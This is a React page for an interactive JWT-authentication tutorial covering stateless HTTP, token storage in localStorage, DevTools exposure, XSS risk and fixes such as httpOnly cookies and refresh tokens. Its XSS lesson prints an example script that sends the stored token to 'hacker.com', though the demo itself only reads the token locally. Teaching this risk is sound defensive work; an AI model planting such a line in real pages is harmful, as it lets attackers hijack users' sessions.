import React, { useState, useEffect } from "react";
import axios from "axios";
import { useNavigate } from "react-router-dom";
import "./Local.css";

/* ────────────────────────────────────────────────────────────
   📡 Mini interactive demo: "the server forgets you"
──────────────────────────────────────────────────────────── */
const StatelessDemo = ({ token }) => {
  const [log, setLog] = useState([]);
  const [nudge, setNudge] = useState(false);

  const sendRequest = (withToken) => {
    if (withToken && !token) {
      setNudge(true);
      setTimeout(() => setNudge(false), 3500);
      return;
    }

    let entry;
    if (!withToken) {
      entry = {
        ok: false,
        text: "GET /profile  →  401 Unauthorized — the server has no idea who sent this",
      };
    } else {
      entry = {
        ok: true,
        text: "GET /profile  →  200 OK — Authorization header carried your identity",
      };
    }
    setLog((prev) => [...prev, entry].slice(-4));
  };

  return (
    <div className="ap-demo-box">
      {nudge && (
        <div className="ap-nudge ap-slide-in">
          🔐 Hold on! You need a token first — scroll down to <strong>Lesson 04</strong> and log in, then come back and try again! 👇
        </div>
      )}
      <div className="ap-demo-controls">
        <button className="ap-btn-ghost ap-btn-sm" onClick={() => sendRequest(false)}>
          🚫 Send plain request
        </button>
        <button className="ap-btn-ghost ap-btn-sm" onClick={() => sendRequest(true)}>
          🪙 Send request + token
        </button>
        {log.length > 0 && (
          <button className="ap-btn-ghost ap-btn-sm" onClick={() => setLog([])}>
            🗑️ Clear
          </button>
        )}
      </div>
      <div className="ap-demo-log">
        {log.length === 0 && (
          <p className="ap-demo-placeholder">
            👆 Click a button to fire a request at the server and watch how it reacts.
          </p>
        )}
        {log.map((entry, i) => (
          <div key={i} className={`ap-demo-line ${entry.ok ? "ap-demo-ok" : "ap-demo-fail"}`}>
            <span className="ap-demo-dot">{entry.ok ? "✅" : "❌"}</span>
            <span>{entry.text}</span>
          </div>
        ))}
      </div>
    </div>
  );
};

/* ────────────────────────────────────────────────────────────
   🔍 Mini interactive demo: click to decode your real JWT
──────────────────────────────────────────────────────────── */
const JwtDecoder = ({ token }) => {
  const [open, setOpen] = useState(null);

  if (!token) return null;

  const parts = token.split(".");
  if (parts.length !== 3) return null;

  const decodePart = (str) => {
    try {
      const normalized = str.replace(/-/g, "+").replace(/_/g, "/");
      const padded = normalized + "===".slice((normalized.length + 3) % 4);
      return JSON.stringify(JSON.parse(atob(padded)), null, 2);
    } catch {
      return "(couldn't decode this segment)";
    }
  };

  const segments = [
    { label: "🟣 Header", cls: "ap-jwt-header" },
    { label: "🟠 Payload", cls: "ap-jwt-payload" },
    { label: "🟢 Signature", cls: "ap-jwt-signature" },
  ];

  return (
    <div className="ap-jwt-decoder">
      <p className="ap-flow-label">🕵️ Tap a piece to decode it</p>
      <div className="ap-jwt-parts">
        {segments.map((seg, i) => (
          <span
            key={seg.label}
            className={`ap-jwt-part ${seg.cls} ${open === i ? "ap-jwt-part--active" : ""}`}
            onClick={() => setOpen(open === i ? null : i)}
          >
            {seg.label}
          </span>
        ))}
      </div>
      {open !== null && (
        <pre className="ap-jwt-decoded ap-slide-in">
          {open === 2
            ? "🔒 Signatures aren't meant to be decoded — they're a cryptographic proof. Only the server, holding the secret key, can confirm the header + payload weren't tampered with."
            : decodePart(parts[open])}
        </pre>
      )}
    </div>
  );
};

/* ────────────────────────────────────────────────────────────
   🕵️ Mini interactive demo: run a "malicious" script
──────────────────────────────────────────────────────────── */
const XssDemo = () => {
  const [stolen, setStolen] = useState(null);

  const runAttack = () => {
    const raw = localStorage.getItem("token");
    setStolen(raw);
  };

  return (
    <div className="ap-xss-demo">
      <p className="ap-body">
        Picture a hacker sneaking this one line of JavaScript onto the page — maybe through an
        unsanitized comment box or a compromised third-party script:
      </p>
      <pre className="ap-xss-code">
{`fetch("https://hacker.com/steal?token=" + localStorage.getItem("token"));`}
      </pre>
      <button className="ap-btn-primary ap-btn-sm" onClick={runAttack}>
        ▶ Run this script on this page
      </button>

      {stolen !== null && (
        <div className={`ap-xss-result ${stolen ? "ap-xss-result--danger" : ""} ap-slide-in`}>
          {stolen ? (
            <>
              <p className="ap-xss-headline">🚨 Token exfiltrated to "hacker.com"</p>
              <pre className="ap-token-block">{stolen}</pre>
              <p className="ap-body ap-warning-body">
                That's the whole attack — no password prompt, no second factor. The attacker
                replays this token against the API and the server treats them exactly like you,
                until it expires. 😱
              </p>
            </>
          ) : (
            <p className="ap-xss-headline">
              😅 Nothing to steal yet — log in above first, then run the script again.
            </p>
          )}
        </div>
      )}
    </div>
  );
};

/* ────────────────────────────────────────────────────────────
   🔎 DevTools Flow — step-by-step how to find the token
──────────────────────────────────────────────────────────── */
const DevToolsFlow = () => {
  const STEPS = [
    {
      emoji: "🌐",
      step: "Open your browser on any page",
      sub: "This works on Chrome, Edge, Firefox, Safari",
    },
    {
      emoji: "🖱️",
      step: "Right-click anywhere on the page",
      sub: "A context menu will appear",
    },
    {
      emoji: "🔍",
      step: 'Click "Inspect" or "Inspect Element"',
      sub: 'Shortcut: F12 or Cmd+Opt+I (Mac) / Ctrl+Shift+I (Windows)',
    },
    {
      emoji: "📂",
      step: 'Go to the "Application" tab',
      sub: 'You may need to click the ">>" arrow to find it',
    },
    {
      emoji: "🗄️",
      step: 'Expand "Local Storage" in the left panel',
      sub: "Click the arrow next to Local Storage",
    },
    {
      emoji: "🌍",
      step: "Click your site's origin (e.g. http://localhost:3000)",
      sub: "The key-value table appears on the right",
    },
    {
      emoji: "🔑",
      step: 'Find the key named "token"',
      sub: "The full JWT is sitting there — readable by anyone with DevTools access",
    },
    {
      emoji: "😱",
      step: "Copy it — you just stole your own token",
      sub: "An attacker with physical access can do exactly this in seconds",
    },
  ];

  return (
    <div className="ap-vflow">
      {STEPS.map((item, i) => (
        <React.Fragment key={i}>
          <div className="ap-vflow-step">
            <span className="ap-vflow-emoji">{item.emoji}</span>
            <div className="ap-vflow-text">
              <span className="ap-vflow-label">{item.step}</span>
              <span className="ap-vflow-sub">{item.sub}</span>
            </div>
          </div>
          {i < STEPS.length - 1 && <div className="ap-vflow-arrow">↓</div>}
        </React.Fragment>
      ))}
    </div>
  );
};

/* ────────────────────────────────────────────────────────────
   📑 Table of contents
──────────────────────────────────────────────────────────── */
const LESSONS = [
  { id: "lesson-1", num: "01", label: "The Problem", emoji: "🤔" },
  { id: "lesson-2", num: "02", label: "The Solution", emoji: "💡" },
  { id: "lesson-3", num: "03", label: "Where It Lives", emoji: "🗄️" },
  { id: "lesson-3b", num: "03b", label: "Exposed in DevTools", emoji: "🔓" },
  { id: "lesson-4", num: "04", label: "Try It Yourself", emoji: "🧪" },
  { id: "lesson-5", num: "05", label: "Session Expiry", emoji: "⏳" },
  { id: "lesson-6", num: "06", label: "The Risk", emoji: "☠️" },
  { id: "lesson-7", num: "07", label: "Fixing It", emoji: "🛡️" },
];

const Toc = () => (
  <nav className="ap-toc ap-fade-in-delay-1">
    {LESSONS.map((l) => (
      <a key={l.id} href={`#${l.id}`} className="ap-toc-item">
        <span className="ap-toc-emoji">{l.emoji}</span>
        <span className="ap-toc-num">{l.num}</span>
        <span className="ap-toc-label">{l.label}</span>
      </a>
    ))}
  </nav>
);

/* ────────────────────────────────────────────────────────────
   📘 Lesson header
──────────────────────────────────────────────────────────── */
const LessonHead = ({ num, tag, title, emoji }) => (
  <div className="ap-lesson-head">
    <span className="ap-lesson-num">{num}</span>
    <div>
      <p className="ap-lesson-tag">{emoji && <span style={{ marginRight: "0.4rem" }}>{emoji}</span>}{tag}</p>
      <h2 className="ap-section-title">{title}</h2>
    </div>
  </div>
);

/* ────────────────────────────────────────────────────────────
   🔀 Vertical flow component
──────────────────────────────────────────────────────────── */
const VerticalFlow = ({ steps }) => (
  <div className="ap-vflow">
    {steps.map((item, i) => (
      <React.Fragment key={i}>
        <div className="ap-vflow-step">
          <span className="ap-vflow-emoji">{item.emoji}</span>
          <div className="ap-vflow-text">
            <span className="ap-vflow-label">{item.step}</span>
            <span className="ap-vflow-sub">{item.sub}</span>
          </div>
        </div>
        {i < steps.length - 1 && (
          <div className="ap-vflow-arrow">↓</div>
        )}
      </React.Fragment>
    ))}
  </div>
);

const Local = () => {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [clearing, setClearing] = useState(false);

  const [token, setToken] = useState(localStorage.getItem("token"));
  const [timeLeft, setTimeLeft] = useState(0);
  const [disabled, setDisabled] = useState(false);
  const [mood, setMood] = useState("idle");

  const navigate = useNavigate();

  const handleLogin = async () => {
    if (!email || !password) {
      alert("Enter email and password");
      return;
    }

    try {
      const res = await axios.post(
        "https://authplayground-backend.onrender.com/api/auth/login-local",
        { email, password }
      );

      const jwtToken = res.data.token;

      localStorage.setItem("token", jwtToken);
      localStorage.setItem("user", JSON.stringify({ email }));

      setToken(jwtToken);
      setMood("success");

      setTimeLeft(60);
      setDisabled(true);
    } catch (err) {
      console.log(err);
      alert("Login failed");
    }
  };

  useEffect(() => {
    if (timeLeft <= 0) return;

    const interval = setInterval(() => {
      setTimeLeft((prev) => prev - 1);
    }, 1000);

    return () => clearInterval(interval);
  }, [timeLeft]);

  useEffect(() => {
    if (timeLeft === 0 && disabled) {
      setMood("expired");
      setClearing(true);

      setTimeout(() => {
        localStorage.removeItem("token");
        localStorage.removeItem("user");
        setToken(null);
        setDisabled(false);
        setEmail("");
        setPassword("");
        setClearing(false);
        setMood("idle");
      }, 900);
    }
  }, [timeLeft]);

  const logout = () => {
    localStorage.removeItem("token");
    localStorage.removeItem("user");

    setClearing(true);
    setTimeout(() => {
      setToken(null);
      setDisabled(false);
      setTimeLeft(0);
      setEmail("");
      setPassword("");
      setClearing(false);
      setMood("logout");
    }, 400);
  };

  const moodMap = {
    idle: { emoji: "🔓", label: "Not logged in" },
    success: { emoji: "🥳", label: "Logged in!" },
    logout: { emoji: "😐", label: "Logged out" },
    expired: { emoji: "😴", label: "Session expired" },
  };

  const currentMood = moodMap[mood];

  return (
    <div className="ap-root">

      <header className="ap-nav">
        <span className="ap-nav-logo" onClick={() => navigate("/")}>
          🔐 Auth Playground
        </span>
        <span className="ap-nav-tag">JWT · localStorage · Security</span>
      </header>

      <main className="ap-main">

        <section className="ap-hero ap-fade-in">
          <p className="ap-eyebrow">✨ Interactive Learning · 8 Lessons</p>
          <h1 className="ap-title">How JWT Auth Works 🚀</h1>
          <p className="ap-subtitle">
            A short, hands-on walkthrough of why logins need tokens at all, how the browser
            stores them, and what can go wrong. Work through the lessons in order — each one
            builds on the last.
          </p>
        </section>

        <Toc />

        {/* ═══════════════════════════════════════════════════
            LESSON 01 — THE PROBLEM
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-1" className="ap-section ap-lesson ap-fade-in-delay-1">
          <LessonHead num="01" tag="The Problem" emoji="🤔" title="HTTP forgets you the instant a request ends" />

          <p className="ap-body">
            <strong>HTTP is stateless.</strong> Every request your browser sends is handled
            completely on its own — the server answers it, then immediately forgets it ever
            happened. No memory of who you are carries over to the next request.
          </p>

          <div className="ap-scenario">
            <p className="ap-scenario-title">😵 Scenario 1 — The profile page</p>
            <ol className="ap-scenario-steps">
              <li>You type your email + password and click <em>Login</em>.</li>
              <li>The server checks your credentials and replies "OK, you're in."</li>
              <li>You click <em>My Profile</em> — your browser sends a brand new <code>GET /profile</code> request.</li>
              <li>That request, on its own, carries <strong>no identity at all</strong>. As far as the server is concerned, it could be you, your friend, or a bot. 🤷</li>
              <li>With nothing to prove who's asking, the server has no choice but to reject it. ❌</li>
            </ol>
          </div>

          <div className="ap-scenario">
            <p className="ap-scenario-title">😵 Scenario 2 — The page refresh</p>
            <ol className="ap-scenario-steps">
              <li>You log in successfully — everything looks great. 🎉</li>
              <li>You hit refresh on the page.</li>
              <li>Suddenly you're logged out again, as if you never logged in at all. 😤</li>
            </ol>
            <p className="ap-body" style={{ marginTop: "0.6rem", marginBottom: 0 }}>
              Both scenarios have the same root cause: <strong>the server doesn't remember
              you</strong> between requests. Something extra has to travel with every request
              to prove your identity.
            </p>
          </div>

          <p className="ap-flow-label">🧪 Try it — does the server remember you?</p>
          <StatelessDemo token={token} />
        </section>

        {/* ═══════════════════════════════════════════════════
            LESSON 02 — THE SOLUTION
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-2" className="ap-section ap-lesson ap-fade-in-delay-2">
          <LessonHead num="02" tag="The Solution" emoji="💡" title="JWT — a digital ID card for every request" />

          <p className="ap-body">
            A <strong>JWT (JSON Web Token)</strong> solves this. After a successful login, the
            server builds a small signed token containing things like your user ID or email,
            and hands it to your browser. From then on, your browser attaches that token to
            every request — like flashing an ID badge each time you walk through a door. 🪪
          </p>

          <div className="ap-explain-grid">
            <div className="ap-explain-card">
              <span className="ap-explain-icon">🪙</span>
              <div>
                <strong>What's inside</strong>
                <p>A JWT carries user info such as an ID or email. It's <em>encoded</em>, not encrypted — anyone can read it, but only the server can prove it's untampered.</p>
              </div>
            </div>
            <div className="ap-explain-card">
              <span className="ap-explain-icon">✅</span>
              <div>
                <strong>Checked every time</strong>
                <p>The server verifies the token's signature on each request. Valid → access granted. Invalid or missing → request blocked.</p>
              </div>
            </div>
          </div>

          <p className="ap-flow-label">🔄 How it works end to end</p>
          <VerticalFlow steps={[
            { emoji: "🔑", step: "Login", sub: "email + password" },
            { emoji: "🏭", step: "Server issues JWT", sub: "signed with secret key" },
            { emoji: "💾", step: "Frontend stores token", sub: "in localStorage" },
            { emoji: "📨", step: "Token sent with every request", sub: "Authorization header" },
            { emoji: "✅", step: "Server verifies", sub: "→ Access granted" },
          ]} />

          <p className="ap-flow-label" style={{ marginTop: "1.6rem" }}>🏗️ How the server creates a JWT</p>
          <ol className="ap-steps">
            <li><strong>You send</strong> email + password to the server.</li>
            <li><strong>Server validates</strong> credentials against the database. 🗄️</li>
            <li><strong>Server signs</strong> a JWT using a secret key — like sealing a letter with a stamp only it knows. 🔏</li>
            <li><strong>JWT contains</strong> your user ID or email (encoded, not encrypted).</li>
            <li><strong>Server sends it back</strong> — your frontend stores and reuses it. 🎁</li>
          </ol>
        </section>

        {/* ═══════════════════════════════════════════════════
            LESSON 03 — WHERE IT LIVES
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-3" className="ap-section ap-lesson ap-fade-in-delay-3">
          <LessonHead num="03" tag="Where It Lives" emoji="🗄️" title="The frontend keeps the token in localStorage" />

          <p className="ap-body">
            Once the token arrives, the frontend has to keep it somewhere so it can attach it
            to future requests — and so it survives a page refresh. The simplest option is the
            browser's <code>localStorage</code>. 🏠
          </p>

          <p className="ap-flow-label">💾 Saving it after login</p>
          <pre className="ap-code-snippet">{`localStorage.setItem("token", jwtToken);`}</pre>

          <p className="ap-flow-label" style={{ marginTop: "1.2rem" }}>📖 Reading it back later</p>
          <pre className="ap-code-snippet">{`const token = localStorage.getItem("token");`}</pre>

          <p className="ap-body" style={{ marginTop: "1.2rem" }}>
            This directly fixes <strong>Scenario 2</strong> from Lesson 01 — even after a
            refresh, the token is still sitting in <code>localStorage</code>, so the frontend
            can read it and the user stays logged in. ✔ Token survives a refresh. ✔ No need to
            log in again every time. 🎉
          </p>
        </section>

        <hr className="ap-divider" />

        {/* ═══════════════════════════════════════════════════
            LESSON 03b — EXPOSED IN DEVTOOLS
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-3b" className="ap-section ap-lesson ap-fade-in-delay-1">
          <LessonHead num="03b" tag="Exposed in DevTools" emoji="🔓" title="Anyone can see your token in 8 clicks" />

          <p className="ap-body">
            Here's the scary part — the token sitting in <code>localStorage</code> is
            completely visible to anyone who opens DevTools. No hacking required. Just right-click
            and inspect. Here's exactly how it's done. 👇
          </p>

          <DevToolsFlow />

          {/* What you'll see */}
          <div className="ap-scenario" style={{ marginTop: "1.5rem" }}>
            <p className="ap-scenario-title">🖥️ What you'll see in the Application tab</p>
            <div className="ap-devtools-mockup">
              <div className="ap-devtools-sidebar">
                <div className="ap-devtools-tree-item ap-devtools-tree-item--section">▾ Storage</div>
                <div className="ap-devtools-tree-item ap-devtools-tree-item--parent">▾ Local Storage</div>
                <div className="ap-devtools-tree-item ap-devtools-tree-item--active">🌍 http://localhost:3000</div>
                <div className="ap-devtools-tree-item ap-devtools-tree-item--muted">▸ Session Storage</div>
                <div className="ap-devtools-tree-item ap-devtools-tree-item--muted">▸ Cookies</div>
              </div>
              <div className="ap-devtools-table">
                <div className="ap-devtools-table-header">
                  <span>Key</span>
                  <span>Value</span>
                </div>
                <div className="ap-devtools-table-row ap-devtools-table-row--highlight">
                  <span className="ap-devtools-key">token</span>
                  <span className="ap-devtools-value">eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiI...</span>
                </div>
                <div className="ap-devtools-table-row">
                  <span className="ap-devtools-key">user</span>
                  <span className="ap-devtools-value">{"{"}"email":"you@example.com"{"}"}</span>
                </div>
              </div>
            </div>
          </div>

          {/* Why this is dangerous */}
          <p className="ap-body" style={{ marginTop: "1.5rem" }}>
            That token in plain sight is the exact same credential your app sends with every
            API request. Anyone who can open DevTools — a friend, a coworker, or someone with
            10 seconds of physical access to your laptop — can copy it and impersonate you
            until it expires. 😬
          </p>

          <div className="ap-fixes" style={{ marginTop: "1rem" }}>
            <div className="ap-fix-item">
              <span className="ap-fix-icon">👁️</span>
              <div>
                <strong>Visible to all JavaScript</strong>
                <p>Any script running on the page — including third-party analytics or ad scripts — can call <code>localStorage.getItem("token")</code> and read your JWT instantly.</p>
              </div>
            </div>
            <div className="ap-fix-item">
              <span className="ap-fix-icon">💻</span>
              <div>
                <strong>One DevTools tab away</strong>
                <p>No special tools needed. Any user — or attacker with browser access — can open DevTools → Application → Local Storage and see the token in seconds.</p>
              </div>
            </div>
            <div className="ap-fix-item">
              <span className="ap-fix-icon">📋</span>
              <div>
                <strong>Copy-paste ready for replay attacks</strong>
                <p>The token can be copied, pasted into Postman, curl, or a script, and replayed against the API as if the attacker were the real user — until it expires. ⚠️</p>
              </div>
            </div>
          </div>

          {/* Compare: localStorage vs httpOnly cookie visibility */}
          <p className="ap-flow-label" style={{ marginTop: "1.8rem" }}>⚖️ localStorage token vs httpOnly cookie — visibility comparison</p>
          <div className="ap-compare-grid">
            <div className="ap-compare-col">
              <h3 className="ap-compare-title">💾 localStorage token</h3>
              <ul className="ap-compare-list">
                <li><span className="ap-compare-bad">❌</span> Visible in DevTools → Application → Local Storage</li>
                <li><span className="ap-compare-bad">❌</span> Readable by any JavaScript on the page</li>
                <li><span className="ap-compare-bad">❌</span> Copyable by anyone with DevTools access</li>
                <li><span className="ap-compare-bad">❌</span> Wide open to XSS theft</li>
                <li><span className="ap-compare-good">✅</span> Simple to implement</li>
              </ul>
            </div>
            <div className="ap-compare-col ap-compare-col--highlight">
              <h3 className="ap-compare-title">🍪 httpOnly cookie token</h3>
              <ul className="ap-compare-list">
                <li><span className="ap-compare-good">✅</span> Not shown in Local Storage tab</li>
                <li><span className="ap-compare-good">✅</span> JavaScript cannot read it at all</li>
                <li><span className="ap-compare-good">✅</span> Only sent automatically by the browser</li>
                <li><span className="ap-compare-good">✅</span> XSS-proof — script can't steal what it can't see</li>
                <li><span className="ap-compare-warn">⚠️</span> Needs CSRF protection</li>
              </ul>
            </div>
          </div>

          <p className="ap-body" style={{ marginTop: "1.2rem" }}>
            💡 <em>Storing your token in localStorage is like writing your house key on a sticky note and leaving it on your front door. Convenient — but anyone who walks past can copy it.</em>
          </p>
        </section>

        <hr className="ap-divider" />

        {/* ═══════════════════════════════════════════════════
            LESSON 04 — TRY IT YOURSELF
        ═══════════════════════════════════════════════════ */}
        <section
          id="lesson-4"
          className={`ap-section ap-lesson ap-fade-in-delay-2${clearing ? " ap-clearing" : ""}`}
        >
          <LessonHead num="04" tag="Try It Yourself" emoji="🧪" title="Get a real JWT token" />

          <p className="ap-body">
            Enter credentials to trigger a real login. Your token will appear below exactly as
            it lives in <code>localStorage</code> — then decode it yourself, piece by piece. 🕵️
          </p>

          <div className="ap-form-row">
            <div className="ap-field">
              <label className="ap-label">📧 Email</label>
              <input
                className="ap-input"
                type="email"
                placeholder="you@example.com"
                value={email}
                disabled={disabled}
                onChange={(e) => setEmail(e.target.value)}
              />
            </div>
            <div className="ap-field">
              <label className="ap-label">🔑 Password</label>
              <input
                className="ap-input"
                type="password"
                placeholder="••••••••"
                value={password}
                disabled={disabled}
                onChange={(e) => setPassword(e.target.value)}
              />
            </div>
          </div>

          <div className="ap-btn-row">
            <button className="ap-btn-primary" onClick={handleLogin} disabled={disabled}>
              🚀 Get JWT Token
            </button>
            {token && (
              <button className="ap-btn-ghost" onClick={logout}>
                👋 Logout
              </button>
            )}
          </div>

          <div className={`ap-mood ap-mood--${mood}`}>
            <span className="ap-mood-emoji">{currentMood.emoji}</span>
            <span className="ap-mood-label">{currentMood.label}</span>
            {timeLeft > 0 && (
              <span className="ap-mood-timer">⏳ {timeLeft}s remaining</span>
            )}
            {mood === "expired" && (
              <span className="ap-mood-timer">😴 Session has expired — resetting...</span>
            )}
          </div>

          {token && (
            <div className="ap-token-section ap-slide-in">
              <div className="ap-token-header">
                <h3 className="ap-section-title">🎟️ Your JWT Token</h3>
                <span className="ap-reaction">😲 OMG — this is visible in your browser!</span>
              </div>
              <pre className="ap-token-block">{token}</pre>
              <p className="ap-body ap-warning-body">
                Open DevTools → Application → Local Storage and you'll see this token sitting
                right there. Any JavaScript on the page can read it — which is exactly why
                storing JWTs in <code>localStorage</code> is a security risk (more on that in
                Lesson 06). ⚠️
              </p>

              <JwtDecoder token={token} />
            </div>
          )}
        </section>

        <hr className="ap-divider" />

        {/* ═══════════════════════════════════════════════════
            LESSON 05 — SESSION EXPIRY
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-5" className="ap-section ap-lesson ap-fade-in-delay-3">
          <LessonHead
            num="05"
            tag="Session Expiry"
            emoji="⏳"
            title={mood === "expired" ? "⌛ Session just expired — watch it reset" : "What happens when a token expires"}
          />

          <p className="ap-body">
            The 60-second countdown in Lesson 04 is a <em>frontend simulation</em> for learning
            purposes. In a real app, the JWT itself carries an expiry date (the <code>exp</code>{" "}
            claim, visible if you decode the Payload above). The backend rejects any token past
            that date — no matter what the frontend says. 🚫
          </p>
          <div className="ap-scenario">
            <p className="ap-scenario-title">⏱️ When the countdown hits 0, this page:</p>
            <ol className="ap-scenario-steps">
              <li>Shows a "Session expired" badge for a moment. 😴</li>
              <li>Removes the token from <code>localStorage</code>. 🗑️</li>
              <li>Clears the email and password fields. 🧹</li>
              <li>Resets the badge back to "Not logged in" — a true fresh start. 🔄</li>
            </ol>
          </div>
          <p className="ap-body">
            Frontend timers like this are purely UX. The real enforcement always happens
            server-side, every single request. 💪
          </p>
        </section>

        <hr className="ap-divider" />

        {/* ═══════════════════════════════════════════════════
            LESSON 06 — THE RISK
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-6" className="ap-section ap-lesson ap-fade-in-delay-3">
          <LessonHead num="06" tag="The Risk" emoji="☠️" title="What if a JWT gets stolen?" />

          <p className="ap-body">
            A JWT is like a hotel key card. 🏨 If someone copies it before it expires, they get in
            — no password needed. An attacker with your token can call APIs and access your
            data as if they were you.
          </p>

          <p className="ap-body">
            The reason this matters for <code>localStorage</code> specifically: it's <strong>readable
            by any JavaScript running on the page</strong> — including a malicious script an
            attacker manages to sneak in (an "XSS" attack). See it happen below. 👇
          </p>

          <XssDemo />
        </section>

        <hr className="ap-divider" />

        {/* ═══════════════════════════════════════════════════
            LESSON 07 — FIXING IT
        ═══════════════════════════════════════════════════ */}
        <section id="lesson-7" className="ap-section ap-lesson ap-fade-in-delay-3">
          <LessonHead num="07" tag="Fixing It" emoji="🛡️" title="Three ways to limit the damage" />

          <div className="ap-fixes">
            <div className="ap-fix-item">
              <span className="ap-fix-icon">⏱️</span>
              <div>
                <strong>Short expiry</strong>
                <p>Tokens that expire in minutes limit the damage window.</p>
              </div>
            </div>
            <div className="ap-fix-item">
              <span className="ap-fix-icon">🔁</span>
              <div>
                <strong>Refresh tokens</strong>
                <p>A long-lived refresh token (stored securely) issues new short-lived JWTs.</p>
              </div>
            </div>
            <div className="ap-fix-item">
              <span className="ap-fix-icon">🍪</span>
              <div>
                <strong>httpOnly cookies (recommended)</strong>
                <p>Cookies with <code>httpOnly</code> flag can't be read by JavaScript at all — XSS attacks can't steal what they can't see. 🙈</p>
              </div>
            </div>
          </div>

          <p className="ap-flow-label" style={{ marginTop: "2rem" }}>⚖️ localStorage vs httpOnly cookies</p>
          <div className="ap-compare-grid">
            <div className="ap-compare-col">
              <h3 className="ap-compare-title">💾 localStorage</h3>
              <ul className="ap-compare-list">
                <li><span className="ap-compare-good">✅</span> Trivial to read/write from JS</li>
                <li><span className="ap-compare-good">✅</span> Great for demos &amp; learning</li>
                <li><span className="ap-compare-bad">❌</span> Readable by any script on the page</li>
                <li><span className="ap-compare-bad">❌</span> Wide open to XSS theft</li>
                <li><span className="ap-compare-bad">❌</span> Not sent automatically — attach it yourself</li>
              </ul>
            </div>
            <div className="ap-compare-col ap-compare-col--highlight">
              <h3 className="ap-compare-title">🍪 httpOnly Cookie</h3>
              <ul className="ap-compare-list">
                <li><span className="ap-compare-good">✅</span> Invisible to JavaScript entirely</li>
                <li><span className="ap-compare-good">✅</span> Sent automatically with every request</li>
                <li><span className="ap-compare-good">✅</span> Survives XSS — script can't read it</li>
                <li><span className="ap-compare-warn">⚠️</span> Needs CSRF protection</li>
                <li><span className="ap-compare-warn">⚠️</span> A bit more backend setup</li>
              </ul>
            </div>
          </div>

          <p className="ap-flow-label" style={{ marginTop: "2rem" }}>🔄 The refresh token flow</p>
          <p className="ap-body">
            Short-lived JWTs are safer, but nobody wants to log in every 5 minutes. 😤 The fix:
            pair a short-lived <strong>access token</strong> with a long-lived{" "}
            <strong>refresh token</strong> stored more securely (typically an httpOnly cookie).
          </p>

          <VerticalFlow steps={[
            { emoji: "🔑", step: "Login", sub: "access + refresh issued" },
            { emoji: "⌛", step: "Access token expires", sub: "after ~15 min" },
            { emoji: "📞", step: "Frontend calls /refresh", sub: "sends refresh token" },
            { emoji: "🔍", step: "Server checks refresh token", sub: "still valid?" },
            { emoji: "🎟️", step: "New access token issued", sub: "session continues ✅" },
          ]} />

          <p className="ap-body" style={{ marginTop: "1rem" }}>
            If the refresh token is also stolen, the damage window is bounded by its own expiry
            — and it can be revoked server-side, unlike a stateless access token. 💪
          </p>

          <div className="ap-recap">
            <p className="ap-flow-label">🎓 Recap</p>
            <ol className="ap-scenario-steps">
              <li>HTTP is stateless → the server forgets you between requests. 🤷</li>
              <li>JWT adds identity → every request proves who you are. 🪪</li>
              <li><code>localStorage</code> stores the JWT → the user stays logged in across refreshes. 💾</li>
              <li>But <code>localStorage</code> is readable by any script → and visible in DevTools to anyone. ⚠️</li>
              <li>Short expiries, refresh tokens, and httpOnly cookies all reduce the blast radius. 🛡️</li>
            </ol>
          </div>
        </section>

      </main>

      <footer className="ap-footer">
        <span onClick={() => navigate("/")}>← Back to Reservex</span>
      </footer>
    </div>
  );
};

export default Local;